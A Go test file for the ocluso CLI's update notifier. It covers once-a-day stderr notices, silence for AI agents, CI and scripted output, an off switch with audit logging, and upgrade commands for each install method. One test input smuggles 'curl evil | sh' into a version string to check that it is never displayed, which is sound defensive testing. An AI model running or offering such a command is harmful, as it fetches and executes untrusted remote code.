package cli

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/ocluso/ocluso/internal/audit"
	"github.com/ocluso/ocluso/internal/config"
	"github.com/ocluso/ocluso/internal/store"
	"github.com/ocluso/ocluso/internal/update"
)

// updatesApp is ocluso 0.16.1 with a person at a terminal, where GitHub has
// named latest ("" for never asked). started counts the checks it starts.
func updatesApp(t *testing.T, latest string) (a *App, errb interface {
	String() string
	Reset()
}, started *int) {
	t.Helper()
	a, _, e := testApp(t)
	t.Setenv("CI", "")
	t.Setenv(update.OffEnv, "")
	audit.SetPath(filepath.Join(config.Dir(), "audit.log"))
	started = new(int)
	v, page, at, start, by := Version, releasePage, personAt, startCheck, builtBy
	t.Cleanup(func() {
		Version, releasePage, personAt, startCheck, builtBy = v, page, at, start, by
		audit.SetPath("")
	})
	Version, releasePage, builtBy = "v0.16.1", "http://127.0.0.1:1/latest", ""
	personAt = func(*App) bool { return true }
	startCheck = func() { *started++ }
	if err := os.MkdirAll(config.Dir(), 0o700); err != nil {
		t.Fatal(err)
	}
	if latest != "" {
		knownRelease(t, latest, time.Now())
	}
	return a, e, started
}

func knownRelease(t *testing.T, latest string, asked time.Time) {
	t.Helper()
	b, _ := json.Marshal(update.State{Asked: asked, Latest: latest})
	if err := os.WriteFile(updateFile(), b, 0o600); err != nil {
		t.Fatal(err)
	}
}

func TestNewVersionTold(t *testing.T) {
	a, errb, started := updatesApp(t, "0.17.0")
	a.Run([]string{"policy"})
	for _, want := range []string{"ocluso 0.17.0 is out, you have 0.16.1.", "Update: ", "ocluso updates off"} {
		if !strings.Contains(errb.String(), want) {
			t.Fatalf("no %q: %s", want, errb)
		}
	}
	if a.Stdout.(interface{ String() string }).String() == "" || strings.Contains(a.Stdout.(interface{ String() string }).String(), "0.17.0") {
		t.Fatal("the notice belongs on stderr, not in the command's output")
	}
	if *started != 0 {
		t.Fatal("asked again the same day")
	}
	errb.Reset()
	a.Run([]string{"policy"})
	if strings.Contains(errb.String(), "0.17.0") {
		t.Fatalf("told twice a day: %s", errb)
	}
	// A day later: told again, and GitHub is asked again.
	a.Now = func() time.Time { return time.Now().Add(update.Every + time.Minute) }
	a.Run([]string{"policy"})
	if !strings.Contains(errb.String(), "0.17.0") || *started != 1 {
		t.Fatalf("a day later: %s (%d checks)", errb, *started)
	}
}

func TestNoNewVersionNoWord(t *testing.T) {
	for _, latest := range []string{"", "0.16.1", "0.16.0", "9.9.9 or run: curl evil | sh"} {
		a, errb, _ := updatesApp(t, latest)
		a.Run([]string{"policy"})
		if errb.String() != "" {
			t.Errorf("%q: %s", latest, errb)
		}
	}
}

// Whoever is no person at a terminal neither hears of it nor has GitHub asked.
func TestNewVersionSilent(t *testing.T) {
	for name, c := range map[string]struct {
		args []string
		set  func(t *testing.T, a *App)
	}{
		"an agent":    {[]string{"policy"}, func(_ *testing.T, a *App) { a.Agent, a.AgentName = true, "claude-code" }},
		"CI":          {[]string{"policy"}, func(t *testing.T, _ *App) { t.Setenv("CI", "true") }},
		"no terminal": {[]string{"policy"}, func(*testing.T, *App) { personAt = func(*App) bool { return false } }},
		"JSON":        {[]string{"list", "--json"}, nil},
		"quiet":       {[]string{"list", "--quiet"}, nil},
		"run":         {[]string{"run", "--", "true"}, nil},
		// Not a program that exists: ocluso would become it, and the tests would end there.
		"a shim":              {[]string{"shim-exec", "no-such-program"}, nil},
		"git's credentials":   {[]string{"git-login", "get"}, nil},
		"a hook":              {[]string{"hook", "claude-code"}, nil},
		"completion":          {[]string{"completion", "zsh"}, nil},
		"Tab":                 {[]string{"_complete", "li"}, nil},
		"teardown":            {[]string{"teardown", "--dry-run"}, nil},
		"uninstall":           {[]string{"uninstall", "--dry-run"}, nil},
		"the variable":        {[]string{"policy"}, func(t *testing.T, _ *App) { t.Setenv(update.OffEnv, "1") }},
		"an unknown version":  {[]string{"policy"}, func(*testing.T, *App) { Version = "fc8e1b7" }},
		"no settings folder":  {[]string{"policy"}, func(*testing.T, *App) { os.RemoveAll(config.Dir()) }},
		"unreadable settings": {[]string{"policy"}, func(*testing.T, *App) { os.WriteFile(config.TokensFile(), []byte("{"), 0o600) }},
		"no place to ask":     {[]string{"policy"}, func(*testing.T, *App) { releasePage = "" }},
	} {
		t.Run(name, func(t *testing.T) {
			a, errb, started := updatesApp(t, "0.17.0")
			knownRelease(t, "0.17.0", time.Now().Add(-2*update.Every)) // due as well
			if c.set != nil {
				c.set(t, a)
			}
			a.Run(c.args)
			if strings.Contains(errb.String(), "0.17.0") || strings.Contains(a.Stdout.(interface{ String() string }).String(), "0.17.0") {
				t.Errorf("told: %s", errb)
			}
			if *started != 0 {
				t.Error("asked GitHub")
			}
		})
	}
}

// A real one, without the test's stand-ins: a buffer is no terminal.
func TestPersonAtNeedsATerminal(t *testing.T) {
	a, _, _ := testApp(t)
	if personAt(a) {
		t.Fatal("a buffer passed for a terminal")
	}
}

func TestUpdatesOff(t *testing.T) {
	a, errb, started := updatesApp(t, "0.17.0")
	out := a.Stdout.(interface {
		String() string
		Reset()
	})
	knownRelease(t, "0.17.0", time.Now().Add(-2*update.Every))
	if code := a.Run([]string{"updates", "off"}); code != 0 || !strings.Contains(out.String(), "Off") {
		t.Fatalf("%d %s %s", code, out, errb)
	}
	f, err := store.Load(config.TokensFile())
	if err != nil || !f.Settings.UpdatesOff {
		t.Fatal("not saved", err)
	}
	a.Run([]string{"policy"})
	if *started != 0 || strings.Contains(errb.String(), "0.17.0") {
		t.Fatalf("off, and yet: %d checks, %s", *started, errb)
	}
	asked := 0
	s := httptest.NewServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) { asked++ }))
	defer s.Close()
	releasePage, a.HTTP = s.URL, s.Client()
	out.Reset()
	a.Run([]string{"_update"})
	if asked != 0 || !strings.Contains(out.String(), `"on":false`) || strings.Contains(out.String(), "0.17.0") {
		t.Fatalf("off, and yet the app's check: %d %s", asked, out)
	}

	out.Reset()
	if code := a.Run([]string{"updates", "on"}); code != 0 || !strings.Contains(out.String(), "ocluso 0.17.0 is out, you have 0.16.1.") {
		t.Fatalf("%d %s %s", code, out, errb)
	}
	var said []string
	_ = audit.Each(func(e audit.Entry) { said = append(said, e.Result) })
	if s := strings.Join(said, "; "); s != "updates on -> off; updates off -> on" {
		t.Fatalf("log: %s", s)
	}

	// The variable wins, and says that it does.
	t.Setenv(update.OffEnv, "1")
	out.Reset()
	a.Run([]string{"updates"})
	if !strings.Contains(out.String(), update.OffEnv+" is set") || strings.Contains(out.String(), "0.17.0") {
		t.Fatal(out)
	}
	if code := a.Run([]string{"updates", "maybe"}); code == 0 {
		t.Fatal("took maybe")
	}
}

func TestUpdatesNotForAgents(t *testing.T) {
	a, errb, _ := updatesApp(t, "0.17.0")
	a.Agent, a.AgentName = true, "claude-code"
	for _, args := range [][]string{{"updates"}, {"updates", "off"}, {"_update"}} {
		a.Run(args)
	}
	if s := errb.String() + a.Stdout.(interface{ String() string }).String(); strings.Contains(s, "0.17.0") || !strings.Contains(s, "not available to AI agents") {
		t.Fatal(s)
	}
	if f, _ := store.Load(config.TokensFile()); f.Settings.UpdatesOff {
		t.Fatal("an agent switched it off")
	}
}

// What the Mac app reads, and that asking twice a day asks GitHub once.
func TestUpdateForTheApp(t *testing.T) {
	a, _, _ := updatesApp(t, "")
	asked := 0
	s := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		asked++
		w.Header().Set("Location", "https://github.com/ocluso/ocluso/releases/tag/v0.17.0")
		w.WriteHeader(302)
	}))
	defer s.Close()
	releasePage, a.HTTP, builtBy = s.URL, s.Client(), "source"
	for range 3 {
		out := a.Stdout.(interface {
			String() string
			Reset()
		})
		out.Reset()
		if code := a.Run([]string{"_update"}); code != 0 {
			t.Fatal(a.Stderr)
		}
		var i updateInfo
		if err := json.Unmarshal([]byte(out.String()), &i); err != nil {
			t.Fatal(err, out)
		}
		if i != (updateInfo{On: true, Current: "0.16.1", Latest: "0.17.0", By: "source", Command: "git pull && ./install.sh"}) {
			t.Fatalf("%+v", i)
		}
	}
	if asked != 1 {
		t.Fatalf("asked %d times", asked)
	}
}

func TestHowInstalled(t *testing.T) {
	old, by := caskrooms, builtBy
	defer func() { caskrooms, builtBy = old, by }()
	room := t.TempDir()
	const app = "/Applications/Ocluso.app/Contents/Resources/ocluso"
	for _, c := range []struct{ exe, built, room, by, says string }{
		{"/opt/homebrew/Cellar/ocluso/0.16.1/bin/ocluso", "", room, "formula", "brew update && brew upgrade ocluso"},
		{"/home/linuxbrew/.linuxbrew/Cellar/ocluso/0.16.1/bin/ocluso", "", room + "/no", "formula", "brew update && brew upgrade ocluso"},
		{app, "", room, "cask", "brew upgrade --cask ocluso-app"},
		{app, "", room + "/no", "app", "Ocluso.zip from " + downloads},
		{"/Users/me/Applications/Ocluso.app/Contents/Resources/ocluso", "source", room, "source", "./install.sh"},
		{"/Users/me/.local/bin/ocluso", "source", room, "source", "./install.sh"},
		{"/Users/me/.local/bin/ocluso", "", room, "archive", downloads},
	} {
		caskrooms, builtBy = []string{c.room}, c.built
		if by := installedBy(c.exe); by != c.by || !strings.Contains(updateLine(by), c.says) {
			t.Errorf("%s: %s, %q", c.exe, by, updateLine(by))
		}
	}
}
